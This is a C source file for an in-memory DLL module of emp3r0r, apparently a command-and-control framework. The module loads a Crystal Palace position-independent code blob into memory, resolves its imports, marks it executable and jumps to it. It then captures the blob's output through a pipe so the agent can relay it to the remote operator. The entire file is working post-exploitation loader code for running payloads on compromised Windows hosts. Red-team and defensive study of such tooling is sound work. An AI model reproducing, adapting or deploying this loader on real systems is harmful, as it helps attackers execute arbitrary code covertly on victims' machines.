/*
 * Crystal-Kit PICO loader (emp3r0r DLL module)
 *
 * Port of the Sliver "crystal-loader.x64.dll" extension from
 * https://github.com/licitrasimone/crystal-kit-sliver to emp3r0r's in-memory
 * DLL module format (the same shape as the built-in COFFLoader DLL).
 *
 * The emp3r0r agent loads this DLL in memory, passes a Crystal Palace PICO
 * (.bin) blob through the exported LoadAndRun function, and unloads the DLL
 * after the call returns. The blob is either a raw postex PIC produced with
 * the bundled postex-loader spec or a PICO container produced directly from
 * the C agent's COFF objects. Containers are validated and relocated by
 * pico_container.c before the entry point runs.
 *
 * When runtime args are supplied they are passed to the PICO entry as:
 *
 *     "<write_handle_hex>|<args>"
 *
 * The PICO's embedded DLL can write its stdout/stderr to that inherited pipe
 * handle; this loader drains the pipe and returns the output through the
 * goCallback so the agent forwards it to the C2/terminal.
 *
 * LoadAndRun uses the COFFLoader wire format:
 *   [4-byte header][entry/mode blob][PICO blob][args blob]
 * where each blob is a uint32 length prefix followed by that many bytes.
 */

#define WIN32_LEAN_AND_MEAN
// clang-format off
#include <windows.h>
#include <limits.h>
#include <stdint.h>
#include <stdarg.h>
#include <stdio.h>
#include <string.h>

// clang-format on
/* Reuse the COFFLoader BOF compatibility layer instead of reimplementing the
 * BeaconDataParse/BeaconDataExtract wire format. */
#include "beacon_compatibility.h"
#include "pico_container.h"

typedef int (*goCallback)(char *, int);

#ifdef BUILD_DLL
#define EXPORT __declspec(dllexport)
#else
#define EXPORT __declspec(dllimport)
#endif

EXPORT int __cdecl LoadAndRun(char *argsBuffer, uint32_t bufferSize,
                              goCallback callback);

/* ------------------------------------------------------------------------- */
/* Output helper                                                             */
/* ------------------------------------------------------------------------- */
static void report(goCallback cb, const char *fmt, ...) {
  if (cb == NULL) {
    return;
  }

  char buf[1024];
  va_list ap;
  va_start(ap, fmt);
  int n = vsnprintf(buf, sizeof(buf), fmt, ap);
  va_end(ap);

  if (n < 0) {
    n = 0;
  }
  if ((size_t)n >= sizeof(buf)) {
    n = sizeof(buf) - 1;
  }
  cb(buf, n);
}

/* ------------------------------------------------------------------------- */
/* Pipe reader: drains the PICO output while the PICO runs.                  */
/* ------------------------------------------------------------------------- */
#define PIPE_OUT_CAP (4 * 1024 * 1024)

typedef struct {
  HANDLE hRead;
  char *buf;
  DWORD len;
  DWORD cap;
  volatile BOOL stop;
} reader_state_t;

/* Drain the read end while the PICO runs. PeekNamedPipe + a bounded ReadFile
 * keeps the thread non-blocking so the main thread can stop it safely, and it
 * keeps draining (discarding overflow) once the capture buffer is full so a
 * chatty DLL can never deadlock on a full pipe. */
static DWORD WINAPI reader_thread(LPVOID param) {
  reader_state_t *rs = (reader_state_t *)param;
  char discard[4096];
  DWORD avail = 0;
  DWORD n = 0;

  for (;;) {
    if (!PeekNamedPipe(rs->hRead, NULL, 0, NULL, &avail, NULL)) {
      break;
    }

    if (avail == 0) {
      if (rs->stop) {
        break;
      }
      Sleep(10);
      continue;
    }

    if (rs->len < rs->cap) {
      if (avail > rs->cap - rs->len) {
        avail = rs->cap - rs->len;
      }
      if (!ReadFile(rs->hRead, rs->buf + rs->len, avail, &n, NULL) || n == 0) {
        break;
      }
      rs->len += n;
    } else {
      /* capture buffer is full: drain and discard to keep the pipe flowing */
      if (avail > sizeof(discard)) {
        avail = sizeof(discard);
      }
      if (!ReadFile(rs->hRead, discard, avail, &n, NULL) || n == 0) {
        break;
      }
    }
  }

  return 0;
}

/* ------------------------------------------------------------------------- */
/* PICO container import callbacks and image release                         */
/* ------------------------------------------------------------------------- */
static uintptr_t pico_load_library_cb(const char *name, void *ctx) {
  (void)ctx;
  return (uintptr_t)LoadLibraryA(name);
}

static uintptr_t pico_get_proc_cb(uintptr_t module, const char *name,
                                  void *ctx) {
  (void)ctx;
  return (uintptr_t)GetProcAddress((HMODULE)module, name);
}

static void pico_release(void *image) {
  if (image != NULL) {
    VirtualFree(image, 0, MEM_RELEASE);
  }
}

/* ------------------------------------------------------------------------- */
/* PICO runner                                                               */
/* ------------------------------------------------------------------------- */
EXPORT int __cdecl LoadAndRun(char *argsBuffer, uint32_t bufferSize,
                              goCallback callback) {
  datap parser;
  memset(&parser, 0, sizeof(parser));
  if (argsBuffer == NULL || bufferSize == 0 || bufferSize > (uint32_t)INT_MAX) {
    report(callback, "[-] empty or oversized loader arguments");
    return 1;
  }
  BeaconDataParse(&parser, argsBuffer, (int)bufferSize);

  /* Blob 1: entry/mode (always "go" from the emp3r0r module system). */
  char *mode = BeaconDataExtract(&parser, NULL);
  (void)mode;

  /* Blob 2: the Crystal Palace PICO blob. */
  int picoSize = 0;
  char *pico = BeaconDataExtract(&parser, &picoSize);

  /* Blob 3: packed BOF-style args buffer ([4-byte total len][typed args]). */
  int argsSize = 0;
  char *args = BeaconDataExtract(&parser, &argsSize);

  if (pico == NULL || picoSize <= 0) {
    report(callback, "[-] no image payload provided");
    return 1;
  }

  /* The module's single optional --args value is packed as the first z-string
   * arg inside the BOF args buffer, so unwrap it before handing it to go(). */
  char *runtimeArgs = NULL;
  if (args != NULL && argsSize > 0) {
    datap argParser;
    memset(&argParser, 0, sizeof(argParser));
    BeaconDataParse(&argParser, args, argsSize);
    int argLen = 0;
    char *argStr = BeaconDataExtract(&argParser, &argLen);
    if (argStr != NULL && argLen > 0 && argStr[0] != '\0') {
      if (memchr(argStr, 0, (size_t)argLen) == NULL) {
        report(callback, "[-] invalid runtime arguments");
        return 1;
      }
      runtimeArgs = argStr;
    }
  }

  /* RW first, never hold RWX. */
  void *mem = NULL;
  void *entry = NULL;
  DWORD oldProtect = 0;
  pico_header container;
  int is_container =
      pico_container_parse((const uint8_t *)pico, (size_t)picoSize, &container);
  if (!is_container &&
      pico_container_looks_like((const uint8_t *)pico, (size_t)picoSize)) {
    report(callback, "[-] invalid image container");
    return 1;
  }

  if (is_container) {
    SIZE_T code_len = (SIZE_T)container.code_length;
    SIZE_T data_len =
        container.data_length > 0 ? (SIZE_T)container.data_length : 1;
    SYSTEM_INFO si;
    GetSystemInfo(&si);
    SIZE_T page = si.dwPageSize != 0 ? (SIZE_T)si.dwPageSize : 4096u;
    if (code_len > SIZE_MAX - (page - 1)) {
      report(callback, "[-] image too large");
      return 1;
    }
    SIZE_T code_alloc = ((code_len + page - 1) / page) * page;
    if (code_alloc == 0 || code_alloc > SIZE_MAX - data_len) {
      report(callback, "[-] image too large");
      return 1;
    }
    SIZE_T total = code_alloc + data_len;
    mem = VirtualAlloc(NULL, total, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (mem == NULL) {
      report(callback, "[-] VirtualAlloc failed");
      return 1;
    }
    uint8_t *pico_data = (uint8_t *)mem + code_alloc;
    pico_import_ops ops;
    memset(&ops, 0, sizeof(ops));
    ops.load_library = pico_load_library_cb;
    ops.get_proc = pico_get_proc_cb;
    ops.load_library_address = (uintptr_t)LoadLibraryA;
    ops.get_proc_address = (uintptr_t)GetProcAddress;
    if (pico_container_apply((const uint8_t *)pico, (size_t)picoSize,
                             (uint8_t *)mem, code_len, pico_data,
                             (size_t)container.data_length, &ops) != 0) {
      pico_release(mem);
      report(callback, "[-] invalid image container");
      return 1;
    }
    if (!VirtualProtect(mem, code_alloc, PAGE_EXECUTE_READ, &oldProtect)) {
      pico_release(mem);
      report(callback, "[-] VirtualProtect failed");
      return 1;
    }
    FlushInstructionCache(GetCurrentProcess(), mem, code_len);
    entry = (uint8_t *)mem + container.entry_address;
  } else {
    if (picoSize > (int)PICO_CONTAINER_MAX_IMAGE_BYTES) {
      report(callback, "[-] raw image too large");
      return 1;
    }
    mem = VirtualAlloc(NULL, (SIZE_T)picoSize, MEM_COMMIT | MEM_RESERVE,
                       PAGE_READWRITE);
    if (mem == NULL) {
      report(callback, "[-] VirtualAlloc failed");
      return 1;
    }
    memcpy(mem, pico, (SIZE_T)picoSize);
    if (!VirtualProtect(mem, (SIZE_T)picoSize, PAGE_EXECUTE_READ,
                        &oldProtect)) {
      pico_release(mem);
      report(callback, "[-] VirtualProtect failed");
      return 1;
    }
    FlushInstructionCache(GetCurrentProcess(), mem, (SIZE_T)picoSize);
    entry = mem;
  }

  /* Set up an anonymous pipe so the PICO's embedded DLL can stream output
   * back through the callback. The pipe is only used when runtime args are
   * present; without args the PICO entry receives NULL (baked args path). */
  HANDLE hRead = NULL, hWrite = NULL;
  reader_state_t rs;
  memset(&rs, 0, sizeof(rs));
  HANDLE hReader = NULL;
  char picoArgs[8192];
  char *picoArgPtr = NULL;

  if (runtimeArgs != NULL) {
    SECURITY_ATTRIBUTES sa;
    sa.nLength = sizeof(sa);
    sa.lpSecurityDescriptor = NULL;
    sa.bInheritHandle = TRUE;

    if (!CreatePipe(&hRead, &hWrite, &sa, 0)) {
      pico_release(mem);
      report(callback, "[-] CreatePipe failed");
      return 1;
    }
    SetHandleInformation(hRead, HANDLE_FLAG_INHERIT, 0);

    int n = snprintf(picoArgs, sizeof(picoArgs), "%llX|%s",
                     (unsigned long long)(UINT_PTR)hWrite, runtimeArgs);
    if (n <= 0 || (size_t)n >= sizeof(picoArgs)) {
      CloseHandle(hWrite);
      CloseHandle(hRead);
      pico_release(mem);
      report(callback, "[-] args too long");
      return 1;
    }
    picoArgPtr = picoArgs;

    rs.hRead = hRead;
    rs.cap = PIPE_OUT_CAP;
    rs.buf = (char *)VirtualAlloc(NULL, PIPE_OUT_CAP, MEM_COMMIT | MEM_RESERVE,
                                  PAGE_READWRITE);
    if (rs.buf == NULL) {
      CloseHandle(hWrite);
      CloseHandle(hRead);
      pico_release(mem);
      report(callback, "[-] output buffer alloc failed");
      return 1;
    }

    hReader = CreateThread(NULL, 0, reader_thread, &rs, 0, NULL);
    if (hReader == NULL) {
      VirtualFree(rs.buf, 0, MEM_RELEASE);
      CloseHandle(hWrite);
      CloseHandle(hRead);
      pico_release(mem);
      report(callback, "[-] CreateThread failed");
      return 1;
    }
  }

  /* Jump to the PICO entrypoint (go() for postex and agent PICOs).
   * Runs synchronously on the current (Go-managed, VEH-protected) thread. */
  ((void(WINAPI *)(void *))entry)(picoArgPtr);

  /* Signal EOF on the write end, wait for the reader, then forward output. */
  if (hWrite != NULL) {
    CloseHandle(hWrite);
  }
  if (hReader != NULL) {
    rs.stop = TRUE;
    /* reader_thread never blocks indefinitely, so this cannot hang */
    WaitForSingleObject(hReader, INFINITE);
    CloseHandle(hReader);
  }
  if (hRead != NULL) {
    CloseHandle(hRead);
  }

  if (rs.buf != NULL) {
    if (rs.len > 0 && callback != NULL) {
      callback(rs.buf, (int)rs.len);
    }
    VirtualFree(rs.buf, 0, MEM_RELEASE);
  }

  pico_release(mem);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
  (void)lpvReserved;

  if (fdwReason == DLL_PROCESS_ATTACH) {
    DisableThreadLibraryCalls(hinstDLL);
  }
  return TRUE;
}
